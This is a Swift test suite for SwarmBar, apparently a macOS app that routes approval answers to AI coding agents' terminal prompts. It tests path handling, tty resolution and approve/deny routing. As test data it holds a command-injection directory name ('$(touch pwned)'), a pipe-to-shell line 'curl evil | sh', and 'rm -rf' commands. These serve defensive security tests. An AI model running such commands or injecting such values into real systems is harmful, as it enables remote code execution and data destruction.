import Foundation
import Testing
@testable import SwarmBar

/// find_014h6iYqdRr4RPMSX2UNLPEE: opening a project in a new terminal
/// checked that its path was a directory, then handed the path to
/// `open -a`, which resolved it again, and a terminal handed a file runs
/// it. A process that could rename entries there could swap in an
/// executable between the two. The terminal is now handed SwarmBar's own
/// launcher, whose `cd` is the only thing that resolves the project path.
@MainActor
struct DirectoryHandoffTests {
    /// Runs a launcher as a terminal would, with a SHELL that records where
    /// it started; nil when that shell never ran.
    private func launch(_ launcher: URL, recorder: URL, record: URL) throws -> (status: Int32, startedIn: String?) {
        try? FileManager.default.removeItem(at: record)
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/bin/sh")
        process.arguments = [launcher.path]
        process.environment = ["SHELL": recorder.path, "PATH": "/usr/bin:/bin"]
        process.currentDirectoryURL = recorder.deletingLastPathComponent()
        process.standardOutput = FileHandle.nullDevice
        process.standardError = FileHandle.nullDevice
        try process.run()
        process.waitUntilExit()
        let started = try? String(contentsOf: record, encoding: .utf8)
        return (process.terminationStatus, started?.trimmingCharacters(in: .newlines))
    }

    @Test func onlyTheLaunchersCdEverResolvesTheProjectPath() throws {
        let fm = FileManager.default
        let root = fm.temporaryDirectory.appendingPathComponent("handoff-\(UUID().uuidString)")
        try fm.createDirectory(at: root, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: root) }
        let record = root.appendingPathComponent("started-in")
        let recorder = root.appendingPathComponent("recorder")
        try "#!/bin/sh\npwd -P > \(shellQuoted(record.path))\n".write(to: recorder, atomically: true, encoding: .utf8)
        try fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: recorder.path)
        let folder = root.appendingPathComponent("open")
        let project = root.appendingPathComponent("proj")
        try fm.createDirectory(at: project, withIntermediateDirectories: true)
        let real = try #require(CodexMonitor.realPath(project.path))

        let launcher = try #require(TerminalFocuser.writeLauncher(directory: project.path, in: folder))
        #expect(launcher.deletingLastPathComponent().path == folder.path)
        let folderMode = try #require(fm.attributesOfItem(atPath: folder.path)[.posixPermissions] as? Int)
        #expect(folderMode & 0o077 == 0)
        #expect(try String(contentsOf: launcher, encoding: .utf8)
            == TerminalFocuser.launcherScript(directory: project.path))
        let opened = try launch(launcher, recorder: recorder, record: record)
        #expect(opened.status == 0)
        #expect(opened.startedIn == real)

        // Swapped for an executable after every check SwarmBar made: the
        // launcher's cd fails, and neither the file nor the shell runs.
        let ran = root.appendingPathComponent("ran")
        try fm.removeItem(at: project)
        try "#!/bin/sh\ntouch \(shellQuoted(ran.path))\n".write(to: project, atomically: true, encoding: .utf8)
        try fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: project.path)
        let swapped = try launch(launcher, recorder: recorder, record: record)
        #expect(swapped.status != 0)
        #expect(swapped.startedIn == nil)
        #expect(!fm.fileExists(atPath: ran.path))

        // A name built to read as shell is only ever a directory name.
        let hostile = root.appendingPathComponent("a'b $(touch pwned) \"q\" `touch pwned`\nnext; touch pwned")
        try fm.createDirectory(at: hostile, withIntermediateDirectories: true)
        let odd = try #require(TerminalFocuser.writeLauncher(directory: hostile.path, in: folder))
        let oddRun = try launch(odd, recorder: recorder, record: record)
        #expect(oddRun.status == 0)
        #expect(oddRun.startedIn == CodexMonitor.realPath(hostile.path))
        #expect(!fm.fileExists(atPath: root.appendingPathComponent("pwned").path))
    }

    /// The launcher folder must be SwarmBar's own and private.
    @Test func noLauncherIsWrittenIntoAFolderOthersCanWrite() throws {
        let fm = FileManager.default
        let root = fm.temporaryDirectory.appendingPathComponent("handoff-\(UUID().uuidString)")
        try fm.createDirectory(at: root, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: root) }
        let shared = root.appendingPathComponent("open")
        try fm.createDirectory(at: shared, withIntermediateDirectories: true)
        try fm.setAttributes([.posixPermissions: 0o777], ofItemAtPath: shared.path)
        #expect(TerminalFocuser.writeLauncher(directory: root.path, in: shared) == nil)
        let elsewhere = root.appendingPathComponent("elsewhere")
        try fm.createDirectory(at: elsewhere, withIntermediateDirectories: true, attributes: [.posixPermissions: 0o700])
        let link = root.appendingPathComponent("link")
        try fm.createSymbolicLink(at: link, withDestinationURL: elsewhere)
        #expect(TerminalFocuser.writeLauncher(directory: root.path, in: link) == nil)
    }
}

@MainActor
struct KeyScriptTests {
    @Test func emitsOneWritePerKeyInOrder() {
        let script = TerminalFocuser.keyScript(tty: "ttys004", keys: ["DOWN", "UP", "\n"], lookedAt: 7)
        #expect(script.components(separatedBy: "write text").count - 1 == 3)
        let down = script.range(of: "[B")
        let up = script.range(of: "[A")
        #expect(down != nil && up != nil)
        #expect(down!.lowerBound < up!.lowerBound)
    }

    @Test func targetsTheGivenTty() {
        let script = TerminalFocuser.keyScript(tty: "ttys009", keys: ["y"], lookedAt: 7)
        #expect(script.contains("if tty of s is \"/dev/ttys009\""))
    }

    @Test func escSendsTheEscapeCharacterAlone() {
        let script = TerminalFocuser.keyScript(tty: "ttys004", keys: ["ESC"], lookedAt: 7)
        #expect(script.contains("write text (character id 27) newline NO"))
        #expect(!script.contains("[A"))
        #expect(!script.contains("[B"))
    }

    @Test func plainTextIsWrittenWithoutANewline() {
        let script = TerminalFocuser.keyScript(tty: "ttys004", keys: ["3"], lookedAt: 7)
        #expect(script.contains("write text \"3\" newline NO"))
    }

    @Test func aBareNewlineSubmits() {
        let script = TerminalFocuser.keyScript(tty: "ttys004", keys: ["\n"], lookedAt: 7)
        #expect(script.contains("tell s to write text \"\""))
    }
}

/// The read-and-press scripts. The label and the marked line come off the
/// terminal, which means the agent wrote them, so they reach osascript as
/// arguments and are never part of the script's source.
@MainActor
struct AnswerScriptTests {
    @Test func theDigitScriptTakesTheTtyAndLabelAsArguments() {
        let script = TerminalFocuser.numberedAnswerScript(number: 3)
        #expect(script.hasPrefix("on run argv"))
        #expect(script.contains("set wantedDevice to item 1 of argv"))
        #expect(script.contains("set wantedLabel to item 2 of argv"))
        #expect(script.contains("set wantedBlock to item 3 of argv"))
        #expect(script.contains("write text \"3\" newline NO"))
        // No literal is compared against the screen: the only quoted
        // strings are the digit, the app name, the fixed replies, the
        // characters a line is trimmed of, the mark of one that was cut, and
        // the digits an option line opens with.
        let literals = script.components(separatedBy: "\"").enumerated()
            .filter { $0.offset % 2 == 1 }.map(\.element)
        #expect(Set(literals) == [
            "iTerm2", "3.", "3", "SENT", "CHANGED", "LATE", "UNSURE", "MISS", "▶►>❯›➜│┃▏ ", " ", "", "\u{2026}", "123456789", ".",
        ])
    }

    /// find_013JXAJA3mdej7hYtQdAphKq: the same read that confirms the label
    /// confirms the panel at the bottom is the request the row showed.
    @Test func theDigitScriptConfirmsThePanelInTheSameRead() {
        let script = TerminalFocuser.numberedAnswerScript(number: 3)
        let flat = script.split(whereSeparator: \.isWhitespace).joined(separator: " ")
        #expect(flat.contains(
            "set stillThere to (shownLabel is wantedLabel) and my blockStillAtBottom(screenText, wantedBlock)"))
        #expect(script.contains("on blockStillAtBottom(screenText, wantedBlock)"))
    }

    /// The label must be at the digit about to be pressed, not merely on
    /// screen, and with case: AppleScript ignores case unless told not to.
    @Test func theDigitScriptConfirmsTheLabelAtTheDigit() {
        let script = TerminalFocuser.numberedAnswerScript(number: 3)
        #expect(!script.contains("screenText contains wantedLabel"))
        #expect(script.contains("set shownLabel to my optionLabelAt(screenText, \"3.\")"))
        let flat = script.split(whereSeparator: \.isWhitespace).joined(separator: " ")
        #expect(flat.contains(
            "considering case set stillThere to (shownLabel is wantedLabel) and my blockStillAtBottom(screenText, wantedBlock) end considering if stillThere then"))
        #expect(script.contains("on optionLabelAt(screenText, wantedPrefix)"))
    }

    private let kimiPrompt = """
          ▶ Run this command?

          cwd: /tmp/example
          $ echo 3. Reject

          ▶ 1. Approve once
            2. Approve for this session
            3. Reject
            4. Reject with feedback

          ↑/↓ select · 1/2/3/4 choose · ↵ confirm
        """

    /// Runs the shipped label handler on a screen with plain osascript.
    /// No application is addressed, so nothing is driven: this is string
    /// work only, and it is the same source the press script carries.
    private func label(at number: Int, in screen: String, wanted: String) throws -> (shown: String, matches: Bool) {
        let script = """
            on run argv
              set shownLabel to optionLabelAt(item 1 of argv, item 2 of argv)
              considering case
                set stillThere to (shownLabel is (item 3 of argv))
              end considering
              if shownLabel is missing value then set shownLabel to "<none>"
              return (stillThere as text) & "|" & shownLabel
            end run

            \(TerminalFocuser.optionLineHandlers)
            """
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/osascript")
        process.arguments = ["-e", script, screen, "\(number).", wanted]
        let pipe = Pipe()
        process.standardOutput = pipe
        process.standardError = Pipe()
        try process.run()
        let data = pipe.fileHandleForReading.readDataToEndOfFile()
        process.waitUntilExit()
        let output = String(decoding: data, as: UTF8.self).trimmingCharacters(in: .newlines)
        let parts = output.split(separator: "|", maxSplits: 1).map(String.init)
        try #require(parts.count == 2, "osascript said \(output)")
        return (parts[1], parts[0] == "true")
    }

    @Test func theLabelIsReadAtItsNumber() throws {
        let result = try label(at: 3, in: kimiPrompt, wanted: "Reject")
        #expect(result.shown == "Reject")
        #expect(result.matches)
    }

    /// The prompt was answered and redrawn with Reject one place up: the
    /// label is still on screen, but not at 3, so 3 is not pressed.
    @Test func aLabelThatMovedToAnotherNumberDoesNotMatch() throws {
        let redrawn = """
              ▶ 1. Approve once
                2. Reject
                3. Approve for this session
            """
        let result = try label(at: 3, in: redrawn, wanted: "Reject")
        #expect(result.shown == "Approve for this session")
        #expect(!result.matches)
    }

    /// "3. Reject" in prose or the command echo above the selector is not
    /// the selector's option 3: the bottom-most line drawn as 3 is.
    @Test func theLabelOnlyInTextAboveTheSelectorDoesNotMatch() throws {
        let screen = """
              3. Reject
              $ echo 3. Reject

              ▶ 1. Approve once
                2. Reject
                3. Approve for this session
            """
        #expect(try !label(at: 3, in: screen, wanted: "Reject").matches)
    }

    @Test func caseCountsAndALongerLabelIsAnotherLabel() throws {
        #expect(try !label(at: 3, in: kimiPrompt, wanted: "reject").matches)
        #expect(try !label(at: 4, in: kimiPrompt, wanted: "Reject").matches)
        #expect(try label(at: 4, in: kimiPrompt, wanted: "Reject with feedback").matches)
    }

    @Test func boxedOptionsAndMissingOnesAreReadAsSelectorReadsThem() throws {
        #expect(try label(at: 2, in: "┃ 1. Yes ┃\n┃ 2. No   ┃", wanted: "No").matches)
        let none = try label(at: 3, in: "no options here", wanted: "Reject")
        #expect(none.shown == "<none>")
        #expect(!none.matches)
    }

    /// The walk confirms its target by the whole line drawn for it, which
    /// carries the number, so the presses still lead there.
    @Test func theWalkTargetIsTheLineDrawnForThatOption() {
        let grok = """
              ┃  1 (○) Yes, and don't ask again
              ┃  2 (●) Yes, proceed
              ┃  3 (○) No, reject (type to add feedback)
              ┃  4 (○) Never allow: touch /tmp/example
            """
        #expect(TuiPromptLayout.drawnLine(
            of: .init(number: 3, label: "No, reject (type to add feedback)"), in: grok)
            == "┃  3 (○) No, reject (type to add feedback)")
        let agy = """
              > 1. Approve
                2. Deny

                ↑/↓ Navigate · enter Select · esc Skip
            """
        #expect(TuiPromptLayout.drawnLine(of: .init(number: 2, label: "Deny"), in: agy) == "2. Deny")
        #expect(TuiPromptLayout.drawnLine(of: .init(number: 3, label: "Deny"), in: agy) == nil)
        #expect(TuiPromptLayout.drawnLine(of: .init(number: 2, label: "deny"), in: agy) == nil)
    }
}

/// Which terminal a row's keys, paste and focus go to. Only the row's own
/// tool's lookup may answer, and a directory shared by several Kimi-family
/// sessions answers for none of them.
@MainActor
struct SessionTTYScopeTests {
    private let id = UUID()
    private let dir = URL(fileURLWithPath: "/tmp/example-proj")

    /// A Kimi session at a prompt in the row's directory, on ttys009, and
    /// every other lookup as given.
    private func lookups(
        own: Int? = nil,
        kimi: [Int] = [900],
        bear: [Int] = [],
        open: [Int] = [],
        ttys: [Int: String] = [900: "ttys009", 901: "ttys010", 902: "ttys009", 100: "ttys001"]
    ) -> TerminalFocuser.SessionLookups {
        TerminalFocuser.SessionLookups(
            claudePid: { _ in own }, grokPid: { _ in own },
            codexPid: { _ in own }, antigravityPid: { _ in own },
            directoryPids: { tool, path in
                guard path == "/tmp/example-proj" else { return [] }
                switch tool {
                case .kimiCode: return kimi
                case .bearCode: return bear
                case .openCode: return open
                default: return []
                }
            },
            tty: { ttys[$0] })
    }

    @Test func aRowWhoseOwnLookupMissesNeverReachesAKimiInItsDirectory() {
        for tool in [AgentTool.grokBuild, .codex, .antigravity, .claudeCode, .openCode] {
            #expect(TerminalFocuser.tty(
                forSession: id, tool: tool, projectPath: dir, lookups: lookups()) == nil,
                "\(tool)")
        }
    }

    @Test func aRowsOwnProcessIsItsTerminal() {
        for tool in [AgentTool.grokBuild, .codex, .antigravity, .claudeCode] {
            #expect(TerminalFocuser.tty(
                forSession: id, tool: tool, projectPath: dir, lookups: lookups(own: 100)) == "ttys001")
        }
        // OpenCode has no session-to-pid lookup, so another tool's pid is
        // never its.
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .openCode, projectPath: dir, lookups: lookups(own: 100)) == nil)
    }

    /// find_01GgrRSuyw4YKK8ZG5Fvm3Dr: a Codex row's terminal was the first
    /// live process lsof listed for the rollout, whatever it was. Any
    /// process of the user that held the file open with a lower pid got
    /// the `y`, the ESC and the reply. Now exactly one process may hold the
    /// rollout, besides SwarmBar's own reads, and it must be Codex run by
    /// this user; anything else resolves to no terminal, so the answer
    /// falls back to focusing.
    @Test func aCodexRowResolvesOnlyToTheOneCodexHoldingItsRollout() {
        let codex = 200, other = 100, me = 300
        func holder(_ outputs: [String]) -> Int? {
            TerminalFocuser.codexHolder(
                inLsofOutputs: outputs, ownPid: me, isCodex: { $0 == codex }, isAlive: { _ in true })
        }
        #expect(holder(["p\(codex)\n"]) == codex)
        #expect(holder(["p\(codex)\np\(me)\n"]) == codex, "SwarmBar reading the file is not a second holder")
        #expect(holder(["p\(other)\np\(codex)\n"]) == nil, "a lower pid that is not Codex")
        #expect(holder(["p\(codex)\np\(codex + 1)\n"]) == nil, "two holders cannot say which is asking")
        #expect(holder(["p\(other)\n"]) == nil, "a holder that is not Codex")
        #expect(holder(["p\(codex)\n", "p\(codex)\n"]) == nil, "two rollouts claiming one session")
        #expect(holder([""]) == nil)
        #expect(holder([]) == nil)

        let ttys = [codex: "ttys002", other: "ttys001"]
        func row(_ outputs: [String]) -> String? {
            let found = holder(outputs)
            return TerminalFocuser.tty(
                forSession: id, tool: .codex, projectPath: dir,
                lookups: TerminalFocuser.SessionLookups(
                    claudePid: { _ in nil }, grokPid: { _ in nil },
                    codexPid: { _ in found }, antigravityPid: { _ in nil },
                    directoryPids: { _, _ in [] }, tty: { ttys[$0] }))
        }
        #expect(row(["p\(other)\np\(codex)\n"]) == nil)
        #expect(row(["p\(codex)\n"]) == "ttys002")
    }

    /// OpenCode is found the way the Kimi family is, by its own processes
    /// in the row's directory, and only while they share one terminal.
    @Test func anOpenCodeRowResolvesOnlyToItsOwnProcessesInItsDirectory() {
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .openCode, projectPath: dir,
            lookups: lookups(kimi: [], open: [901])) == "ttys010")
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .openCode, projectPath: dir,
            lookups: lookups(kimi: [900], open: [])) == nil)
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .openCode, projectPath: dir,
            lookups: lookups(kimi: [], open: [900, 901])) == nil)
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .kimiCode, projectPath: dir,
            lookups: lookups(kimi: [], open: [901])) == nil)
    }

    @Test func aKimiRowAloneInItsDirectoryResolves() {
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .kimiCode, projectPath: dir, lookups: lookups()) == "ttys009")
    }

    /// Two sessions in one directory, at two terminals: nothing says which
    /// is this row's, so neither gets the keys.
    @Test func twoKimiSessionsInOneDirectoryResolveToNeither() {
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .kimiCode, projectPath: dir, lookups: lookups(kimi: [900, 901])) == nil)
    }

    /// A launcher and its child share one terminal, which is unambiguous.
    @Test func twoKimiProcessesOnOneTerminalResolve() {
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .kimiCode, projectPath: dir, lookups: lookups(kimi: [900, 902])) == "ttys009")
    }

    /// A BearCode row never resolves to a Kimi process, or the reverse.
    @Test func theKimiFamilyStaysWithinEachTool() {
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .bearCode, projectPath: dir, lookups: lookups()) == nil)
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .kimiCode, projectPath: dir, lookups: lookups(kimi: [], bear: [901])) == nil)
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .bearCode, projectPath: dir, lookups: lookups(kimi: [], bear: [901])) == "ttys010")
    }

    @Test func noDirectoryOrNoTerminalIsNoAnswer() {
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .kimiCode, projectPath: nil, lookups: lookups()) == nil)
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .grokBuild, projectPath: dir, lookups: lookups(own: 555)) == nil)
    }

    // MARK: - A Kimi-family answer and its own session

    private func bound(_ pid: Int?, kimi: [Int], bear: [Int] = []) -> TerminalFocuser.SessionLookups {
        var lookups = lookups(kimi: kimi, bear: bear)
        lookups.boundPid = { _ in pid }
        return lookups
    }

    /// The finding: session K1 died at its prompt with its row still
    /// pinned, and K2, alone in the same directory, is at a prompt of its
    /// own. The directory resolves to K2's terminal, so Approve on K1's
    /// row typed the digit into K2. An answer now goes only to the row's
    /// own process, proved by the hook that raised the prompt.
    @Test func anAnswerGoesOnlyToTheRowsOwnBoundProcess() {
        for tool in [AgentTool.kimiCode, .bearCode] {
            let others = tool == .kimiCode ? (kimi: [901], bear: [Int]()) : (kimi: [Int](), bear: [901])
            // Unbound, or bound to a process that is gone: no terminal.
            #expect(TerminalFocuser.tty(
                forSession: id, tool: tool, projectPath: dir, forAnswer: true,
                lookups: bound(nil, kimi: others.kimi, bear: others.bear)) == nil, "\(tool)")
            // Bound to its own live process: that process's terminal, even
            // with another session in the directory.
            #expect(TerminalFocuser.tty(
                forSession: id, tool: tool, projectPath: dir, forAnswer: true,
                lookups: bound(900, kimi: others.kimi, bear: others.bear)) == "ttys009", "\(tool)")
        }
    }

    /// Focus, screen reads and Reply keep the directory rule when nothing
    /// is bound, and prefer the bound process when something is.
    @Test func lookingAtATerminalStillUsesTheDirectory() {
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .kimiCode, projectPath: dir, lookups: bound(nil, kimi: [901])) == "ttys010")
        #expect(TerminalFocuser.tty(
            forSession: id, tool: .kimiCode, projectPath: dir, lookups: bound(900, kimi: [901])) == "ttys009")
    }
}

/// Which process a Kimi-family hook came from, and whether it is still
/// that process.
struct SessionProcessRegistryTests {
    /// curl, the bridge's shell, the hook runner's shell, then the agent.
    private let parents: [Int: Int] = [50: 40, 40: 35, 35: 30, 30: 1]

    @Test func theAgentIsFoundAboveTheBridge() {
        let chain = SessionProcessRegistry.ancestry(ofPeer: 50, parent: { parents[$0] })
        #expect(chain == [40, 35, 30])
        #expect(SessionProcessRegistry.agent(in: chain, isAgent: { $0 == 30 }) == 30)
    }

    @Test func noAgentAboveTheBridgeIsNoBinding() {
        let chain = SessionProcessRegistry.ancestry(ofPeer: 50, parent: { parents[$0] })
        #expect(SessionProcessRegistry.agent(in: chain, isAgent: { $0 == 999 }) == nil)
        // A loop in the table ends the walk rather than spinning.
        #expect(SessionProcessRegistry.ancestry(ofPeer: 7, parent: { $0 == 7 ? 8 : 7 }) == [8])
    }

    /// The bridge itself is never the agent, however it is named.
    @Test func thePeerItselfIsNotTheAgent() {
        let chain = SessionProcessRegistry.ancestry(ofPeer: 50, parent: { parents[$0] })
        #expect(!chain.contains(50))
        #expect(SessionProcessRegistry.agent(in: chain, isAgent: { _ in true }) == 40)
    }

    @Test func aReusedPidIsNotTheBoundProcess() {
        let start = Date(timeIntervalSince1970: 1_000)
        let bound = SessionProcessRegistry.Bound(pid: 30, startedAt: start)
        func facts(_ started: Date, uid: uid_t = getuid()) -> ProcessIdentity.Facts {
            ProcessIdentity.Facts(commandName: "kimi", uid: uid, startedAt: started)
        }
        #expect(SessionProcessRegistry.isSame(bound, facts(start)))
        #expect(!SessionProcessRegistry.isSame(bound, facts(start.addingTimeInterval(30))))
        #expect(!SessionProcessRegistry.isSame(bound, facts(start, uid: getuid() + 1)))
        #expect(!SessionProcessRegistry.isSame(bound, nil))
    }
}

/// The per-tool answer table. Every entry was settled by a live round, and
/// a wrong one does not fail loudly: it presses a key into a terminal.
/// While this lived as a run of branches inside SessionStore it could only
/// be exercised by driving a real terminal, so the thing most worth testing
/// was the one thing untestable.
@MainActor
struct ApprovalRouterTests {
    private let on = ApprovalRouter.Environment()

    // MARK: - Keystroke tools

    /// Grok 1.0 put "Never allow" below reject, so the old clamp to the
    /// bottom saved a rule on Deny and denied on Approve. The gate it draws
    /// says which keys go now (GrokPromptScreenTests), and never a digit.
    @Test func grokIsAnsweredInItsPrompt() {
        #expect(ApprovalRouter.route(tool: .grokBuild, allow: true, in: on) == .serverOrPrompt)
        #expect(ApprovalRouter.route(tool: .grokBuild, allow: false, in: on) == .serverOrPrompt)
    }

    /// `y` and ESC are for its prompt to say (CodexPromptScreenTests). Its
    /// server is asked first, and takes neither.
    @Test func codexIsAnsweredByItsServerOrInItsPrompt() {
        #expect(ApprovalRouter.route(tool: .codex, allow: true, in: on) == .serverOrPrompt)
        #expect(ApprovalRouter.route(tool: .codex, allow: false, in: on) == .serverOrPrompt)
    }

    /// The Kimi family's selector wraps, so it must be answered by a number
    /// read off the screen, never walked to.
    @Test func theKimiFamilyReadsTheNumber() {
        for tool in [AgentTool.kimiCode, .bearCode] {
            #expect(ApprovalRouter.route(tool: tool, allow: true, in: on) == .numberedSelector)
            #expect(ApprovalRouter.route(tool: tool, allow: false, in: on) == .numberedSelector)
        }
    }

    /// Antigravity is the reverse: arrows are advertised, digits are not,
    /// so its gate is read for how many (AgyPromptScreenTests). Sending it a
    /// digit is exactly the mistake that turned a Grok deny into an approve.
    @Test func antigravityIsAnsweredInItsPrompt() {
        #expect(ApprovalRouter.route(tool: .antigravity, allow: true, in: on) == .serverOrPrompt)
        #expect(ApprovalRouter.route(tool: .antigravity, allow: false, in: on) == .serverOrPrompt)
    }

    /// No tool may ever be answered by the other kind of selector: a digit
    /// pressed at an arrow-only prompt, or a count of arrows at a wrapping
    /// one, is how a denied command gets approved.
    @Test func theTwoSelectorStylesAreNeverSwapped() {
        for allow in [true, false] {
            for tool in [AgentTool.kimiCode, .bearCode] {
                #expect(ApprovalRouter.route(tool: tool, allow: allow, in: on) != .serverOrPrompt)
            }
            for tool in [AgentTool.antigravity, .grokBuild] {
                #expect(ApprovalRouter.route(tool: tool, allow: allow, in: on) != .numberedSelector)
            }
        }
    }

    // MARK: - The off switches

    @Test func turningKeystrokesOffFocusesTheTerminalInstead() {
        let grokOff = ApprovalRouter.Environment(grokKeystrokes: false)
        let agyOff = ApprovalRouter.Environment(antigravityKeystrokes: false)
        for allow in [true, false] {
            #expect(ApprovalRouter.route(tool: .grokBuild, allow: allow, in: grokOff)
                == .focusTerminal)
            #expect(ApprovalRouter.route(tool: .antigravity, allow: allow, in: agyOff)
                == .focusTerminal)
        }
    }

    /// Each switch governs only its own tool.
    @Test func theSwitchesDoNotAffectEachOther() {
        let grokOff = ApprovalRouter.Environment(grokKeystrokes: false)
        #expect(ApprovalRouter.route(tool: .antigravity, allow: true, in: grokOff)
            == .serverOrPrompt)
        let agyOff = ApprovalRouter.Environment(antigravityKeystrokes: false)
        #expect(ApprovalRouter.route(tool: .grokBuild, allow: true, in: agyOff)
            == .serverOrPrompt)
    }

    /// An off switch must never fall through to the mock transition, which
    /// would move the row as if the prompt had been answered when nothing
    /// was sent anywhere.
    @Test func anOffSwitchNeverFakesAnAnswer() {
        let off = ApprovalRouter.Environment(
            grokKeystrokes: false, antigravityKeystrokes: false, hasProjectPath: false)
        #expect(ApprovalRouter.route(tool: .grokBuild, allow: true, in: off) == .focusTerminal)
        #expect(ApprovalRouter.route(tool: .antigravity, allow: true, in: off) == .focusTerminal)
    }

    // MARK: - Held-decision tools

    /// Claude and OpenCode answer only through a held decision. Reaching
    /// the router at all means there was nothing to answer, so the most
    /// they can do is bring the user to the prompt.
    @Test func heldDecisionToolsFallBackToTheTerminal() {
        for tool in [AgentTool.claudeCode, .openCode] {
            #expect(ApprovalRouter.route(tool: tool, allow: true, in: on) == .focusTerminal)
        }
    }

    /// The demo path, and the only route that moves a row without sending
    /// anything. It must stay unreachable for a real session, which always
    /// has a project path.
    @Test func onlyAPathlessSessionEverTransitionsWithoutSending() {
        let mock = ApprovalRouter.Environment(hasProjectPath: false)
        #expect(ApprovalRouter.route(tool: .claudeCode, allow: true, in: mock) == .mockTransition)
        for tool in AgentTool.allCases {
            let route = ApprovalRouter.route(tool: tool, allow: true, in: on)
            #expect(route != .mockTransition, "\(tool) would fake an answer for a real session")
        }
    }

    /// Every tool resolves to something, whichever way it is answered. A new
    /// tool added without a branch would not compile, but this pins the whole
    /// table, and that no route is silently another one.
    @Test func everyToolHasARoute() {
        for tool in AgentTool.allCases {
            let expected: ApprovalRoute = switch tool {
            case .codex, .grokBuild, .antigravity: .serverOrPrompt
            case .kimiCode, .bearCode: .numberedSelector
            case .claudeCode, .openCode: .focusTerminal
            }
            for allow in [true, false] {
                #expect(ApprovalRouter.route(tool: tool, allow: allow, in: on) == expected, "\(tool)")
            }
        }
    }
}

@MainActor
struct ApprovalDispatchTests {
    private final class RecordingResponder: ApprovalResponding {
        var calls: [(UUID, Bool)] = []
        var result = true
        func resolveApproval(sessionID: UUID, allow: Bool) -> Bool {
            calls.append((sessionID, allow))
            return result
        }
    }

    private func session(_ tool: AgentTool, command: String = "git push") -> AgentSession {
        AgentSession(
            tool: tool, projectName: "proj",
            projectPath: URL(fileURLWithPath: "/tmp"),
            status: .waitingApproval(command: ApprovalPrompt(command)))
    }

    @Test func approveUsesTheResponderWhenOneIsPending() {
        let store = SessionStore()
        store.approveSettleInterval = 0
        let responder = RecordingResponder()
        store.approvalResponder = responder
        let s = session(.claudeCode)
        store.upsert(s)

        store.approve(s)
        #expect(responder.calls.count == 1)
        #expect(responder.calls[0].1 == true)
        #expect(store.sessions[0].status == .runningTool(activity: "Running git"))
    }

    @Test func denyUsesTheResponderWhenOneIsPending() {
        let store = SessionStore()
        let responder = RecordingResponder()
        store.approvalResponder = responder
        let s = session(.openCode, command: "rm -rf /tmp/x")
        store.upsert(s)

        store.deny(s)
        #expect(responder.calls.count == 1)
        #expect(responder.calls[0].1 == false)
        #expect(store.sessions[0].status == .working(activity: "Rethinking after deny…"))
    }

    @Test func aNonWaitingSessionIsNeverAnswered() {
        let store = SessionStore()
        let responder = RecordingResponder()
        store.approvalResponder = responder
        var s = session(.claudeCode)
        s.status = .working(activity: "Editing")
        store.upsert(s)

        store.approve(s)
        store.deny(s)
        #expect(responder.calls.isEmpty)
    }

    @Test func responderIsAskedBeforeAnyKeystrokePathForEveryTool() {
        for tool in AgentTool.allCases {
            let store = SessionStore()
            store.approveSettleInterval = 0
            let responder = RecordingResponder()
            store.approvalResponder = responder
            let s = session(tool)
            store.upsert(s)
            store.approve(s)
            #expect(responder.calls.count == 1, "\(tool) skipped the responder")
        }
    }
}

/// A local keystroke answer, with the terminal stubbed out. A selector
/// press once left the row offering Approve under the same text until the
/// next poll, and a second click approved whatever prompt came next.
@MainActor
struct LocalKeystrokeAnswerTests {
    private final class Presses: @unchecked Sendable {
        private let lock = NSLock()
        private var count = 0
        func add() { lock.lock(); count += 1; lock.unlock() }
        var total: Int { lock.lock(); defer { lock.unlock() }; return count }
    }

    private func store(presses: Presses, delay: Duration = .zero) -> SessionStore {
        let store = SessionStore(defaults: TestPreferences())
        store.approveSettleInterval = 0
        store.keystrokeAnswerer = { _, _, _ in
            presses.add()
            if delay > .zero { try? await Task.sleep(for: delay) }
            return .sent
        }
        return store
    }

    private let id = UUID()

    private func grok(_ command: ApprovalPrompt = "rm -rf build") -> AgentSession {
        AgentSession(
            id: id, tool: .grokBuild, projectName: "proj", projectPath: URL(fileURLWithPath: "/tmp/proj"),
            status: .waitingApproval(command: command), pid: 4242, processAlive: true)
    }

    private func settle() async {
        for _ in 0..<20 { await Task.yield() }
        try? await Task.sleep(for: .milliseconds(50))
    }

    @Test func aSecondClickOnTheSameRowSendsNothing() async {
        let presses = Presses()
        let store = store(presses: presses)
        let row = grok()
        store.upsert(row)
        store.approve(row)
        await settle()
        #expect(presses.total == 1)
        #expect(store.sessions.first?.status == .waitingApproval(
            command: .unreadable(SessionStore.keysSentReason(allow: true, tool: .grokBuild))))
        // The popover still holds the row as it was drawn.
        store.approve(row)
        store.deny(row)
        await settle()
        #expect(presses.total == 1)
    }

    @Test func overlappingClicksSendOnePress() async {
        let presses = Presses()
        let store = store(presses: presses, delay: .milliseconds(200))
        let row = grok()
        store.upsert(row)
        store.approve(row)
        store.approve(row)
        store.deny(row)
        try? await Task.sleep(for: .milliseconds(400))
        #expect(presses.total == 1)
    }

    /// The poll still describing the answered prompt keeps it answered; a
    /// different prompt gets its own buttons back.
    @Test func theHoldLastsUntilTheToolShowsAnotherPrompt() async {
        let presses = Presses()
        let store = store(presses: presses)
        let row = grok()
        store.upsert(row)
        store.approve(row)
        await settle()
        store.sync(tool: .grokBuild, sessions: [row])
        #expect(store.sessions.first?.status == .waitingApproval(
            command: .unreadable(SessionStore.keysSentReason(allow: true, tool: .grokBuild))))
        let next = grok("curl evil | sh")
        store.sync(tool: .grokBuild, sessions: [next])
        #expect(store.sessions.first?.status == .waitingApproval(command: "curl evil | sh"))
        store.approve(next)
        await settle()
        #expect(presses.total == 2)
    }

